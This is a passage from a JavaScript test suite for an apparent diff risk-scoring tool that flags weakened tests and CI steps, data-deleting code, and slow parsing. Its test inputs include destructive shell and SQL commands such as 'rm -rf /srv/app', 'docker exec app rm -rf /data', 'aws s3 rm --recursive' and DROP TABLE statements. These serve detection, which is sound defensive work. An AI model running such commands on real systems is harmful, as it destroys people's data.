    ['tests/a_test.go', 'tests/a_old.go', GO],
  ]) assert.deepEqual(moved(from, to, text), [`weakened check: test file renamed out of the suite: ${from} -> ${to}`], `${from} -> ${to}`);
  for (const [from, to, text] of [
    ['tests/test_api.py', 'tests/test_api_v2.py', PY],
    ['tests/test_api.py', 'tests/api/test_api.py', PY],
    ['tests/test_api.py', 'tests/api_test.py', PY],
    ['tests/test_helpers.py', 'tests/helpers.py', 'def make_user():\n    return 1\n'],
    ['tests/helpers.py', 'tests/support.py', 'def make_user():\n    return 1\n'],
    ['tests/a.test.js', 'tests/a.spec.ts', JS],
    ['src/__tests__/a.test.js', 'src/__tests__/a.js', JS],
    ['tests/a.test.js', 'tests/a.cy.js', JS],
  ]) assert.deepEqual(moved(from, to, text), [], `${from} -> ${to}`);
});

const CI = '.github/workflows/ci.yml';

test('#202: a step whose if is always false is a weakened check', () => {
  const off = `weakened check: CI step turned off: ${CI}`;
  for (const line of ['        if: false', '      - if: false', '        if: ${{ false }}', "        if: 'false'", '        if: false # later', '        if:   false   ', '        if: False', '        if: ${{ false && github.ref }}']) {
    assert.deepEqual(outcome(CI, { add: [line] }).reasons.filter(x => x.startsWith('weakened')), [off], line);
  }
  for (const opts of [{ del: ['        if: false'] }, { del: ['    if: false'], add: ['        if: false'] }, { add: ['        if: false || failure()'] }, { add: ["        if: env.SKIP == 'false'"] }, { add: ['        fail-fast: false'] }, { add: ['        # if: false'] }, { add: ['        if: ${{ !cancelled() }}'] }]) {
    assert.deepEqual(outcome(CI, opts).reasons.filter(x => x.startsWith('weakened')), [], JSON.stringify(opts));
  }
  assert.deepEqual(reasonsOf('deploy/values.yml', { add: ['  if: false'] }), []);
});

const REMOVES_FILES = 'code that removes files';
const CALL_DELETES = 'call that deletes';
const MORE_DELETES = [
  [CALL_DELETES, 'app/users.py', 'Order.objects.filter(user=user).delete()'],
  [CALL_DELETES, 'app/users.py', 'await Order.objects.filter(user=user).adelete()'],
  [CALL_DELETES, 'app/users.py', '    ).delete()'],
  [CALL_DELETES, 'app/users.py', '        .delete()'],
  [CALL_DELETES, 'app/users.py', 'stale_qs.delete()'],
  [CALL_DELETES, 'app/users.py', 'queryset.delete()'],
  [CALL_DELETES, 'app/users.py', 'self.repo.delete(user)'],
  [CALL_DELETES, 'app/users.py', 'user_repository.delete(user.id)'],
  [CALL_DELETES, 'src/users.ts', 'await this.userRepository.delete(id);'],
  [CALL_DELETES, 'src/users.ts', 'await getRepository(User).delete(id);'],
  [CALL_DELETES, 'src/users.ts', 'await prisma.user.deleteMany({});'],
  [REMOVES_FILES, 'src/clean.mjs', 'await fs.promises.rm(dir, { recursive: true });'],
  [REMOVES_FILES, 'src/clean.mjs', "await fs.promises.rm('data', { recursive: true, force: true });"],
];
for (const [why, p, line] of MORE_DELETES) {
  test(`#202: ${line.trim()} in ${p} is tier 2 in both exposures: ${why}`, () => {
    for (const exposure of ['external', 'internal']) assert.deepEqual(riskTier(file(p, { add: [line] }), { exposure }), { tier: 2, reasons: [`${why}: ${p}`] }, exposure);
  });
}

test('#202: an ordinary .delete( is not a deletion of data', () => {
  for (const [p, line] of [
    ['src/cache.ts', 'seen.delete(key);'],
    ['src/cache.ts', 'url.searchParams.delete("page");'],
    ['src/cache.ts', 'repoCache.delete(key);'],
    ['src/cache.ts', 'openRepos.delete(name);'],
    ['src/cache.ts', 'this.byRepoId.get(id).delete(key);'],
    ['src/cache.ts', 'async deleteMany(ids) {'],
    ['src/cache.ts', 'texture(gl).delete();'],
    ['src/cache.ts', '// await prisma.user.deleteMany({});'],
    ['src/files.mjs', 'const text = await fs.promises.readFile(p);'],
    ['app/users.py', 'cache.delete("user")'],
    ['app/users.py', 'sprite.delete()'],
    ['app/users.py', 'def delete(self):'],
    ['app/routes.py', '@router.delete("/orders/{id}")'],
    ['app/routes.py', 'app.router.delete("/orders")'],
    ['tests/test_users.py', 'Order.objects.all().delete()'],
  ]) assert.deepEqual(riskTier(file(p, { add: [line] })), { tier: 1, reasons: [] }, `${p}: ${line}`);
});

test('#202: the instruction files of other agents are not docs', () => {
  for (const p of ['.github/chatmodes/review.chatmode.md', 'output-styles/terse.md', 'plugins/x/output-styles/terse.md', '.clinerules/style.md', 'CONVENTIONS.md', 'pkg/CONVENTIONS.md', '.kiro/steering/tech.md', 'prompts/review.md']) {
    assert.deepEqual(riskTier(edited(p)), { tier: 1, reasons: [] }, p);
  }
  for (const p of ['README.md', 'docs/guide.md', 'docs/conventions.md', 'docs/naming-conventions.md', 'docs/prompts.md', 'docs/output-styles.md', 'docs/kiro.md', '.kiro/specs/login/design.md', 'docs/chatmode.md']) {
    assert.equal(tierOf(edited(p)), 0, p);
  }
});

test('#202: a long hostile line or block is read in linear time', () => {
  const start = Date.now();
  const n = 20000;
  const lines = {
    'web/api.test.ts': ['it('.repeat(n), "test('".repeat(n), 'it.describe'.repeat(n), `test('x', {${' '.repeat(100000)}`, ';'.repeat(n) + ' '.repeat(100000), "test('x', { a".repeat(n)],
    'tests/conftest.py': ['collect_ignore = ['.repeat(n), `collect_ignore${' '.repeat(100000)}`],
    'pkg/a_test.go': ['func ('.repeat(n), `func${' '.repeat(100000)}x`, 't.Errorf'.repeat(n)],
    'src/a.ts': ['repo('.repeat(n), `repo${' '.repeat(100000)}x`, '.'.repeat(100000)],
    'src/a.py': [')'.repeat(100000), `)${' '.repeat(100000)}x`, 'qs_'.repeat(n), `${' '.repeat(100000)}x`],
    [CI]: ['if: false && '.repeat(n), `if:${' '.repeat(100000)}x`, '- '.repeat(50000), ...['if: false', 'if: ${{ false', 'if: ${{ false }}', 'if: false &&', "if: 'false"].map(start => `${start}${' '.repeat(100000)}x`)],
  };
  for (const [p, add] of Object.entries(lines)) for (const line of add) {
    const began = Date.now();
    outcome(p, { add: [line], del: [line] });
    assert.ok(Date.now() - began < 2000, `${p} ${line.slice(0, 20)}: ${Date.now() - began} ms`);
  }
  outcome('web/api.test.ts', { add: Array(50000).fill('') });
  const renamedOneByOne = Array(40000).fill(['-func TestA(t *testing.T) {', '+func TestB(t *testing.T) {']).flat();
  const alternating = Date.now();
  assert.deepEqual(riskTier(['diff --git a/a_test.go b/a_test.go', '--- a/a_test.go', '+++ b/a_test.go', '@@ -1 +1 @@', ...renamedOneByOne].join('\n')).reasons, []);
  assert.ok(Date.now() - alternating < 2000, `renamed one by one: ${Date.now() - alternating} ms`);
  outcome('pkg/a_test.go', { del: Array(20000).fill('func TestA(t *testing.T) {'), add: Array(20000).fill('func TestB(t *testing.T) {') });
  assert.ok(Date.now() - start < 20000, `${Date.now() - start} ms`);
});

test('PR 483 F1: a Map or Set whose name only ends in Repo is not a repository', () => {
  for (const line of ['pendingByRepo.delete(repo);', 'cache.byRepo.delete(name);', 'this.locksPerRepo.delete(id);', 'monorepo.delete(key);', 'by_repo.delete(key);']) {
    for (const exposure of ['external', 'internal']) assert.deepEqual(riskTier(file('src/queue.ts', { add: [line] }), { exposure }), { tier: 1, reasons: [] }, `${exposure}: ${line}`);
  }
  for (const line of ['repo.delete(x);', 'await this.repo.delete(id);', 'await repo?.delete(id);', 'repository.delete(x);', 'await UserRepository.delete(id);', 'await orders_repository.delete(id);']) {
    assert.deepEqual(outcome('src/users.ts', { add: [line] }), { tier: 2, reasons: [`${CALL_DELETES}: src/users.ts`] }, line);
  }
});

test('PR 483 F2: collect_ignore counts for a path pytest could collect tests from, not for another .py file', () => {
  const p = 'conftest.py';
  for (const add of [['collect_ignore = ["setup.py"]'], ['collect_ignore = ["setup.py", "docs/conf.py"]'], ['collect_ignore.append("examples/demo.py")'], ['collect_ignore = [os.path.join(HERE, "setup.py")]'], ['collect_ignore = ["tests/data.json"]'], ['collect_ignore_glob = ["*.txt"]']]) {
    assert.deepEqual(reasonsOf(p, { add }), [], add.join(' '));
  }
  for (const add of [['collect_ignore = ["setup.py", "tests/test_slow.py"]'], ['collect_ignore = ["api_test.py"]'], ['collect_ignore = ["tests/legacy"]'], ['collect_ignore_glob = ["*_py2.py"]'], ['collect_ignore = SLOW'], ['collect_ignore = settings.slow']]) {
    assert.deepEqual(reasonsOf(p, { add }), [`${SKIPPED}: ${p}`], add.join(' '));
  }
});

function changedFile(p, before, after) {
  const [a, b] = [before, after].map(text => text.split('\n'));
  let top = 0;
  while (top < Math.min(a.length, b.length) && a[top] === b[top]) top++;
  let bottom = 0;
  while (bottom < Math.min(a.length, b.length) - top && a.at(-1 - bottom) === b.at(-1 - bottom)) bottom++;
  const from = Math.max(0, top - 3);
  const below = Math.min(3, bottom);
  const context = (start, end) => a.slice(start, end).map(l => ` ${l}`);
  const diff = [`diff --git a/${p} b/${p}`, `--- a/${p}`, `+++ b/${p}`,
    `@@ -${from + 1},${a.length - bottom + below - from} +${from + 1},${b.length - bottom + below - from} @@`,
    ...context(from, top), ...a.slice(top, a.length - bottom).map(l => `-${l}`), ...b.slice(top, b.length - bottom).map(l => `+${l}`),
    ...context(a.length - bottom, a.length - bottom + below)].join('\n');
  return { withHead: riskTier(diff, { readFile: () => after }).reasons, withoutHead: riskTier(diff).reasons, internal: riskTier(diff, { readFile: () => after, exposure: 'internal' }) };
}

const STEP_REMOVED = `weakened check: CI step removed or changed: ${CI}`;
const workflowRunning = (script, { header = 'run: |', shell = '' } = {}) => ['jobs:', '  check:', '    runs-on: ubuntu-latest', '    steps:', '      - uses: actions/checkout@v4', '      - name: Checks', ...(shell ? [`        shell: ${shell}`] : []),
  `        ${header}`, ...script.split('\n').map(l => `          ${l}`), '      - name: Last', '        run: ls'].join('\n');
const ciReasons = (before, after, options) => {
  const { withHead, withoutHead } = changedFile(CI, workflowRunning(before, options), workflowRunning(after, options));
  return [withHead, withoutHead].map(reasons => reasons.filter(r => r.startsWith('weakened')));
};

test('#471: a command removed from a run: block is a weakened check', () => {
  for (const [before, after] of [
    ['npm ci\nnpm test\nnpm run lint', 'npm ci\nnpm run lint'],
    ['npm ci\n[ -f skip ] || npm test', 'npm ci'],
    ['npm ci\n[ -f skip ] || npm test', 'npm ci\n[ -f skip ]'],
    ['npm run lint && npm run types', 'npm run lint'],
    ["npm ci # don't cache\nnpm test\nnpm run lint # it's slow", "npm ci # don't cache\nnpm run lint # it's slow"],
    ["npm ci # don't cache\nnpm test\ngrep 'x' log", "npm ci # don't cache\ngrep 'x' log"],
    ['npm test', 'npm run build'],
    ['npm test', '# npm test'],
    ['npm test', 'echo npm test'],
    ['npm test\nnpm test -- --all', 'npm test -- --all'],
    ['npm test -w a\nnpm test -w b', 'npm test -w a'],
    ['if [ -f x ]; then\n  npm test\n  npm run lint\nfi', 'if [ -f x ]; then\n  npm run lint\nfi'],
  ]) for (const reasons of ciReasons(before, after)) assert.deepEqual(reasons, [STEP_REMOVED], JSON.stringify([before, after]));
});

test('#471: an edit of a run: block that keeps every command gives no reason', () => {
  for (const [before, after] of [
    ['(cd web && npm test)', '(cd web && npm test && npm run lint)'],
    ['(npm test)', 'npm test'],
    ['npm test', '{ npm test; }'],
    ['out=$(npm test)', 'npm test > out'],
    ['npm test>log', 'npm test > log'],
    ['npm test', 'npm test >>"${LOG_DIR}/a b.log" 2>&1'],
    ['npm test', 'npm --prefix web test'],
    ['npm test', 'npm -w web test'],
    ['uv run pytest', 'uv run --with coverage pytest'],
    ['python -m pytest', 'python -W error -m pytest'],
    ['node --test tests/a.mjs', 'node --test --test-reporter spec tests/a.mjs'],
    ['npm test && \\\n  npm run lint', 'npm test\nnpm run lint'],
    ['npm test\nnpm run lint', 'npm run lint\nnpm test'],
    ['npm test -w a\nnpm test -w b', 'npm test -w a -w b'],
    ['npm test', "npm test # it's slow"],
    ["npm test # it's slow && long", 'npm test'],
    ['npm test', 'if [ -f x ]; then\n  npm test\nfi'],
    ['for p in a b; do\n  npm test\ndone', 'for p in a b c; do npm test; done'],
    ['case $1 in\n  main) npm test ;;\nesac', 'case $1 in\n  main|dev) npm test ;;\nesac'],
    ['npm test', 'npm ci\nnpm test'],
    ['files=(a.js b.js)\nnpm test "${files[@]}"', 'files=(\n  a.js # don\'t\n  c.js\n)\nnpm test "${files[@]}"'],
    ['echo "n=$(npm test)"', 'echo "n=$(npm ci && npm test)"'],
    ['export CI=1\nnpm test', 'export CI=2\nnpm test'],
    ['t() (\n  npm ci\n)\nt', 't() (\n  npm ci\n  npm test\n)\nt'],
    ['case $1 in\n  main) (npm ci) ;;\nesac', 'case $1 in\n  main) (npm ci; npm test) ;;\nesac'],
    ['files+=(a.js)\nlocal -a more=(b $(npm test))', 'files+=(c.js)\nlocal -a more=(d\n$(npm test))'],
    ['n=$((n + 1))\nnpm test', 'n=$((n + 2))\nnpm test'],
    ['case "$1" in main) npm test;; *) ls;; esac', 'case "$1" in\n  main)\n    npm test\n    ;;\n  *) ls ;;\nesac'],
  ]) for (const reasons of ciReasons(before, after)) assert.deepEqual(reasons, [], JSON.stringify([before, after]));
});

test('#471: a folded run: block is read as the one line it is', () => {
  const folded = { header: 'run: >-' };
  assert.deepEqual(ciReasons('npm test\n&& npm run lint', 'npm test && npm run lint', folded), [[], []]);
  assert.deepEqual(ciReasons('npm test\n&& npm run lint', 'npm test', folded), [[STEP_REMOVED], [STEP_REMOVED]]);
});

test('#471: only run: scripts hold commands, and a command moved to another step is kept', () => {
  const steps = (...lines) => ['jobs:', '  check:', '    runs-on: ubuntu-latest', '    steps:', ...lines].join('\n');
  const cache = path => steps('      - uses: actions/cache@v4', '        with:', '          path: |', '            ~/.cargo/registry', ...path, '      - run: npm test');
  assert.deepEqual(weakenedIn(cache(['            run: npm test', '            ~/.npm']), cache([])), [STEP_REMOVED]);
  assert.deepEqual(weakenedIn(cache(['            ~/.cargo/git', '            ~/.npm']), cache([])), []);
  assert.deepEqual(weakenedIn(steps('      - run: |', '          npm ci', '          npm test'), steps('      - run: |', '          npm ci', '      - run: npm test')), []);
  assert.deepEqual(weakenedIn(steps('      - run: |', '          npm test', '      - run: npm test'), steps('      - run: |', '          ls', '      - run: npm test')), [STEP_REMOVED]);
});

const stepOf = (above, script, shell = []) => ['jobs:', '  check:', ...above, '    steps:', '      - run: |', ...script.map(l => `          ${l}`), ...shell.map(l => `        ${l}`)].join('\n');
const weakenedIn = (before, after) => changedFile(CI, before, after).withHead.filter(r => r.startsWith('weakened'));

test('#471: only a step known to run in bash, sh or zsh is read', () => {
  const reasonsFor = (above, shell) => weakenedIn(stepOf(above, ['npm ci', 'npm test'], shell), stepOf(above, ['npm ci'], shell));
  const defaults = (shell, at = '    ') => [`${at}defaults:`, `${at}  run:`, `${at}    shell: ${shell}`];
  for (const [above, shell] of [
    [['    runs-on: ubuntu-latest']], [['    runs-on: macos-14 # m1']], [['    runs-on: [self-hosted, linux, "${{ matrix.arch }}"]']], [['    runs-on:', '      - self-hosted', '      - Linux']],
    [['    runs-on: ubuntu-${{ matrix.version }}']], [['    runs-on: windows-latest'], ['shell: bash']], [['    runs-on: ${{ matrix.os }}'], ['shell: "/bin/sh -e {0}"']], [['    runs-on: ${{ matrix.os }}', ...defaults('bash')]], [['    runs-on: windows-latest'], ['shell: zsh {0}']],
  ]) assert.deepEqual(reasonsFor(above, shell), [STEP_REMOVED], JSON.stringify([above, shell]));
  for (const [above, shell] of [
    [['    runs-on: windows-latest']], [['    runs-on: ${{ matrix.os }}']], [["    runs-on: ${{ inputs.win && 'windows-latest' || 'ubuntu-latest' }}"]], [['    runs-on: [self-hosted, build]']],
    [['    runs-on: ubuntu-latest'], ['shell: pwsh']], [['    runs-on: ubuntu-latest'], ['shell: python']], [['    runs-on: ubuntu-latest', ...defaults('pwsh')]], [['    runs-on: ubuntu-latest'], ['shell: ${{ matrix.shell }}']],
  ]) assert.deepEqual(reasonsFor(above, shell), [], JSON.stringify([above, shell]));
});

test('#471: a step that stops being known to run in bash keeps its commands, and another step in another shell replaces none', () => {
  const script = ['npm ci', 'npm test'];
  const linux = stepOf(['    runs-on: ubuntu-latest'], script);
  assert.deepEqual(weakenedIn(linux, stepOf(['    strategy:', '      matrix:', '        os: [ubuntu-latest, windows-latest]', '    runs-on: ${{ matrix.os }}'], script)), []);
  assert.deepEqual(weakenedIn(linux, stepOf(['    runs-on: ${{ matrix.os }}'], ['npm ci'])), [STEP_REMOVED]);
  const windows = ['  windows:', '    runs-on: windows-latest', '    steps:', '      - run: |', '          npm ci `', '            --no-audit', '          npm test'];
  assert.deepEqual(weakenedIn([linux, ...windows].join('\n'), [stepOf(['    runs-on: ubuntu-latest'], ['npm ci']), ...windows].join('\n')), [STEP_REMOVED]);
  assert.deepEqual(weakenedIn([linux, ...windows].join('\n'), [linux, ...windows.slice(0, 5), '            --no-audit `', '            --no-fund', '          npm test'].join('\n')), []);
});

test('#471: a run: key that holds other keys is no script, also with a comment or an anchor beside it', () => {
  for (const top of [['  run:', '    # main job'], ['  run: # main job'], ['  run: &job'], ['  run:', '']]) {
    const job = script => ['on: push', 'jobs:', ...top, '    runs-on: ubuntu-latest', '    steps:', '      - run: |', ...script.map(l => `          ${l}`)].join('\n');
    assert.deepEqual(weakenedIn(job(['npm ci', 'npm test']), job(['npm ci'])), [STEP_REMOVED], top.join('|'));
    assert.deepEqual(weakenedIn(job(['npm ci']), job(['npm ci', 'npm test'])), [], top.join('|'));
  }
  for (const defaults of [['    defaults:', '      run: # all steps', '        shell: bash'], ['    defaults:', '      # all', '      run:', '        # steps', '        shell: bash'], ['    defaults: { run: { shell: bash } }'], ['    defaults:', '      run: { shell: bash }']]) {
    const job = script => ['jobs:', '  check:', '    runs-on: windows-latest', ...defaults, '    steps:', '      - run: |', ...script.map(l => `          ${l}`)].join('\n');
    assert.deepEqual(weakenedIn(job(['npm ci', 'npm test']), job(['npm ci'])), [STEP_REMOVED], defaults.join('|'));
    assert.deepEqual(weakenedIn(job(['npm test --a b']), job(['npm test \\', '  --a b'])), [], defaults.join('|'));
  }
});

const REMOVAL = 'code that removes files: scripts/clean.sh';
const removalReasons = (script, before = 'set -e\nls') => {
  const { withHead, withoutHead, internal } = changedFile('scripts/clean.sh', `#!/bin/sh\n${before}`, `#!/bin/sh\n${script}`);
  return [withHead, withoutHead, internal.tier === 2 ? internal.reasons : internal.reasons.filter(r => r === REMOVAL)];
};

test('#471: rm -rf added in a shell script is code that removes files, in both exposures', () => {
  for (const script of [
    'rm -rf dist', 'rm -fr "$DATA_DIR"', 'rm --recursive --force dist', 'rm "$DIR" -rf', 'sudo -u root rm -rf /srv/app', 'FOO=1 rm -rf dist',
    'if [ -d dist ]; then rm -rf dist; fi', 'cd web && rm -rf dist', 'clean() {\n  rm -rf "$1"\n}', 'case $1 in\n  clean) rm -rf dist ;;\nesac',
    'rm -rf "$tmp" "$DATA_DIR"', 'rm -rf "$tmp" >"$log" "$DATA_DIR"', 'rm -rf "$tmp" 2>/dev/null "$DATA_DIR"', 'rm -rf "$tmp" &>/dev/null "$DATA_DIR"',
    'rm -rf "$tmp/cache"', 'rm -rf "${tmp:-/srv}"', 'rm -rf "$template"', 'trap \'rm -rf "$DATA_DIR"\' EXIT', 'eval "rm -rf $DATA_DIR"',
    'find . -name dist -exec rm -rf {} +', 'ls | xargs rm -rf', 'work=$(mktemp -d)\nwork=/srv\nrm -rf "$work"',
    'rm -rf "$tmp" >|"$log" "$DATA_DIR"', 'clean() (\n  cd web\n  rm -rf dist\n)', 'clean() ( cd web; rm -rf dist )', 'case $1 in\n  a) (rm -rf dist) ;;\nesac', '(case $1 in a) ls;; esac; rm -rf dist)', 'x=(a $(rm -rf dist))', 'case $1 in clean)rm -rf "$DATA_DIR";; esac', 'case $(uname -s) in Darwin)rm -rf "$DATA_DIR";; esac', 'dirs=(a b)\nrm -rf "${dirs[@]}"', 'w=$(mktemp -d); for w in /srv/*; do rm -rf "$w"; done', 'w=$(mktemp -d)\nread -r w\nrm -rf "$w"', 'w=$(mktemp -d)\nw+=/../srv\nrm -rf "$w"',
  ]) assert.deepEqual(removalReasons(script), [[REMOVAL], [REMOVAL], [REMOVAL]], script);
});

test('PR 506 F1: rm -rf in a shell script counts under a test folder too', () => {
  for (const p of ['tests/reset.sh', 'spec/clean.bash']) {
    assert.deepEqual(reasonsOf(p, { add: ['rm -rf "$DATA_DIR"'] }), [`code that removes files: ${p}`]);
    assert.deepEqual(reasonsOf(p, { add: ['rm -rf "$tmp"'] }), []);
  }
});

test('PR 506 F2: a mktemp that may give up is a temp dir, and the rm of a package manager removes no files', () => {
  for (const script of [
    'w=$(mktemp -d || exit 1)\nrm -rf "$w"', 'w=$(mktemp -d 2>/dev/null || mktemp -d -t x)\nrm -rf "$w"', 'w=`(umask 077 && mktemp -d "$d/XXXXXX") 2>/dev/null`\nrm -rf "$w"', 'w=$(command mktemp -d)\nrm -rf "$w"',
    '$sudo rm -rf "$tmp"', 'timeout 5 rm -rf "$tmp"', 'npm rm -r x', 'npm --prefix web rm -r x', 'pnpm rm -r x', 'svn rm -r x',
  ]) assert.deepEqual(removalReasons(script), [[], [], []], script);
  for (const script of [
    'w=$(mktemp -d || echo /srv)\nrm -rf "$w"', 'w=$(mktemp -d | sed s/a/b/)\nrm -rf "$w"', 'w=$(exit 1)\nrm -rf "$w"', 'w=$(mktemp -d >/dev/null; pwd)\nrm -rf "$w"', 'docker exec app rm -rf /data', '$sudo rm -rf "$tmp" /srv', 'ls | xargs rm -rf "$tmp"', 'aws s3 rm --recursive s3://x',
  ]) assert.deepEqual(removalReasons(script), [[REMOVAL], [REMOVAL], [REMOVAL]], script);
});

test('PR 506 F1: whatever prints nothing beside mktemp, and however mktemp is called, the variable holds a temp dir', () => {
  for (const made of [
    'mktemp -d || { echo failed >&2; exit 1; }', 'TMPDIR=/var/tmp mktemp -d', '/usr/bin/mktemp -d', 'sudo -u app mktemp -d', 'env TMPDIR=/x mktemp -d', 'mktemp -d "/tmp/$(basename "$0").XXXXXX"', 'mktemp -d -t "`basename $0`.XXX"',
    'cd /var/tmp && mktemp -d', 'mkdir -p "$root" && mktemp -d "$root/XXXXXX"', 'mktemp -d 2>/dev/null || mktemp -d -t x || { printf "%s\\n" "no dir" 1>&2; exit 1; }', 'if ! mktemp -d; then exit 1; fi', '\n  mktemp -d # it\'s new\n', 'die() { echo "$1" >&2; exit 1; }; mktemp -d', 'as_root /usr/bin/mktemp -d', 'timeout 5 mktemp -d',
  ]) for (const script of [`w=$(${made})\nrm -rf "$w"`, `local w="$(${made})"\ntrap 'rm -rf "$w"' EXIT`]) assert.deepEqual(removalReasons(script), [[], [], []], script);
  for (const made of ['mktemp -d; echo /srv', 'echo "$(mktemp -d)/.."', 'dirname "$(mktemp -d)"', 'mktemp -d && cat dirs', 'echo mktemp', 'which mktemp', 'echo x >&2']) {
    const script = `w=$(${made})\nrm -rf "$w"`;
    assert.deepEqual(removalReasons(script), [[REMOVAL], [REMOVAL], [REMOVAL]], script);
  }
});

test('#471: cleanup of temp dirs held in variables is exempt, wherever it logs to', () => {
  for (const script of [
    'rm -rf "$tmp"', 'rm -rf $TMP_DIR', 'rm -rf -- "$buildTmp"', 'rm -rf "${TMPDIR:?}"', 'rm -rf "${tmp:?not set}" # it\'s done', 'rm -rf "$tmp" "$tmp2"',
    'rm -rf "$tmp" 2>/dev/null', 'rm -rf "$tmp" 2>>"${LOG_FILE}"', 'rm -rf "$tmp" >> "${LOG_DIR}/clean.log" 2>&1', 'rm -rf "$tmp" >>${LOG} 2>&1', 'rm -rf "$tmp" >"a b" </dev/null',
    'rm -rf "$tmp" >|"$log"', 'case $1 in clean) rm -rf "$tmp";; esac', 'trap \'rm -rf "$tmp" 2>/dev/null\' EXIT', 'work="$(mktemp -d)"\ntrap \'rm -rf "$work"\' EXIT', 'clean() {\n  local work=$(mktemp -d)\n  rm -rf "$work"\n}',
    'rm -f dist/a.js', 'git rm -rf dist', 'echo "rm -rf dist"', '# rm -rf dist', 'cat <<EOF\nrm -rf dist\nEOF',
  ]) assert.deepEqual(removalReasons(script), [[], [], []], script);
  assert.deepEqual(removalReasons('if x; then\n  rm -rf dist\nfi', 'rm -rf dist'), [[], [], []]);
  assert.deepEqual(removalReasons('ls', 'rm -rf dist\nls'), [[], [], []]);
});

test('#471: the head decides when a hunk starts inside a quoted text', () => {
  const script = last => `#!/bin/sh\ncat <<EOF\none\ntwo\nthree\nfour\n${last}\nEOF`;
  assert.deepEqual(changedFile('scripts/help.sh', script('five'), script('rm -rf dist')).withHead, []);
});

test('#471: more text than the reading limit, or a bracket that never closes, is never read as harmless', () => {
  const started = performance.now();
  const long = Array.from({ length: 20000 }, (_, i) => `echo ${i}`);
  const script = riskTier(file('scripts/clean.sh', { add: ['rm -rf "$tmp"', ...long] }));
  assert.equal(script.tier, 2);
  const ci = above => weakenedIn(stepOf(above, ['npm ci', 'npm test', ...long]), stepOf(above, ['npm ci', 'npm test -- --all', ...long]));
  assert.deepEqual(ci(['    runs-on: ubuntu-latest']), [STEP_REMOVED]);
  assert.deepEqual(changedFile('scripts/clean.sh', '#!/bin/sh\nls', '#!/bin/sh\nls "$(ls"\nrm -rf "$tmp"').withHead, [REMOVAL]);
  const many = riskTier(Array.from({ length: 200 }, (_, i) => file(`s/${i}.sh`, { add: [`rm -rf "$tmp"; ${'<(|()'.repeat(19000)}`] })).join('\n'));
  assert.equal(many.tier, 2);
  assert.ok(performance.now() - started < 10000);
});

test('#471: a crafted line under the reading limit costs seconds at most and is never read as harmless', () => {
  for (const unit of ['$(', '"$(', '((', '${', '<(', "$(')'", '`', '"', ' ', '! ', '<<E ', '>', '>(a)', '};&', '${{', '$(${', '${((', '((${', '<(|()', '&=(()', ' ${}', 'x=${a} ', '<<E; run: |${$(case x in "> ]]; ']) {
    const line = unit.repeat(Math.ceil(90000 / unit.length));
    const started = performance.now();
    const ci = riskTier(file(CI, { del: [`          npm test ${line}x`], add: ['          ls'] }));
    const sh = riskTier(file('scripts/clean.sh', { add: [`rm -rf dist; ${line}x`] }));
    assert.ok(performance.now() - started < 10000, unit);
    assert.deepEqual([ci.reasons.includes(STEP_REMOVED), sh.tier], [true, 2], unit);
  }
});

const SQL_DELETE = p => `SQL that deletes data: ${p}`;

test('#643: removing columns from a SELECT or reading data gives no SQL deletion reason', () => {
  const cases = [
    ['app/queries.py', { del: ['SELECT id, old_col, delete FROM perms'], add: ['SELECT id, delete FROM perms'] }],
    ['app/queries.py', { del: ['SELECT id, old_col, TRUNCATE(price, 2) FROM items'], add: ['SELECT id, TRUNCATE(price, 2) FROM items'] }],
    ['app/queries.py', { del: ['SELECT id, old_col, truncate FROM items'], add: ['SELECT id, truncate FROM items'] }],
    ['app/queries.py', { del: ['    old_col,'], add: ['    name'] }],
    ['src/format.rs', { add: ['text.truncate(80);', 'std::mem::drop(handle);'] }],
    ['app/format.py', { add: ['def truncate(s, n): return s[:n]', 'df.drop(columns=["old"])'] }],
    ['templates/row.html', { add: ['<span class="truncate">{{ name }}</span>', '<div class="truncate block">x</div>'] }],
    ['src/ui.ts', { add: ['const label = "Click delete from the menu";', 'const hint = "drag and drop table rows";'] }],
    ['app/queries.py', { add: ['x = query("SELECT id FROM items")  # replaces DELETE FROM old'] }],
    ['src/queries.ts', { add: ['const q = "SELECT id FROM items"; // DELETE FROM old', '/* DROP TABLE old */'] }],
    ['app/queries.py', { add: ['    -- DELETE FROM old', '    SELECT id FROM items -- TRUNCATE old', 'ALTER TABLE t ADD COLUMN x int -- DROP COLUMN y', "conn.execute('ALTER TABLE t ADD COLUMN x int -- DROP COLUMN y')"] }],
    ['app/queries.py', { del: ['conn.execute("DELETE FROM old_cache")', 'conn.execute("TRUNCATE old_cache")', 'conn.execute("DROP TABLE old_cache")', 'conn.execute("ALTER TABLE t DROP COLUMN old")'] }],
  ];
  for (const [p, opts] of cases) {
    const r = riskTier(file(p, opts));
    assert.ok(!r.reasons.includes(SQL_DELETE(p)), `${p} ${JSON.stringify(opts)}: ${r.reasons.join('; ')}`);
  }
});

test('#643: DELETE in a test helper folder or conftest gives no SQL deletion reason', () => {
  for (const p of ['tests/helpers/db.py', 'src/testing/db.ts', 'app/test_helpers/db.py', 'src/test-utils/db.ts', 'src/test_support/db.rs', 'e2e/helpers/db.ts', 'conftest.py']) {
    const r = riskTier(file(p, { add: ['db.execute("DELETE FROM orders")'] }));
    assert.equal(r.tier, 1, `${p}: ${r.reasons.join('; ')}`);
    assert.ok(!r.reasons.includes(SQL_DELETE(p)), `${p}: ${r.reasons.join('; ')}`);
  }
});

test('#643: DELETE in a helper imported only by tests gives no SQL deletion reason, and fails closed otherwise', () => {
  const repoRisk = (diff, files) => riskTier(diff, {
    readFile: p => files[p] ?? null,
    listFiles: () => Object.keys(files),
  });
  const pyHelper = 'helpers/db.py';
  const pyDiff = file(pyHelper, { add: ['conn.execute("DELETE FROM orders")'] });
  assert.deepEqual(repoRisk(pyDiff, { [pyHelper]: 'conn.execute("DELETE FROM orders")\n', 'tests/test_api.py': 'from helpers.db import reset\n', 'app/main.py': 'import os\n' }), { tier: 1, reasons: [] });
  assert.deepEqual(repoRisk(pyDiff, { [pyHelper]: 'conn.execute("DELETE FROM orders")\n', 'helpers/setup.py': 'from . import db\n', 'tests/test_api.py': 'from helpers.setup import boot\n' }), { tier: 1, reasons: [] });
  assert.deepEqual(repoRisk(pyDiff, { [pyHelper]: 'conn.execute("DELETE FROM orders")\n', 'tests/test_api.py': 'from helpers.db import reset\n', 'app/main.py': 'from helpers import db\n' }), { tier: 2, reasons: [SQL_DELETE(pyHelper)] });
  assert.deepEqual(repoRisk(pyDiff, { [pyHelper]: 'conn.execute("DELETE FROM orders")\n', 'app/main.py': 'import os\n' }), { tier: 2, reasons: [SQL_DELETE(pyHelper)] });
  assert.deepEqual(riskTier(pyDiff), { tier: 2, reasons: [SQL_DELETE(pyHelper)] });

  const jsHelper = 'support/db.mjs';
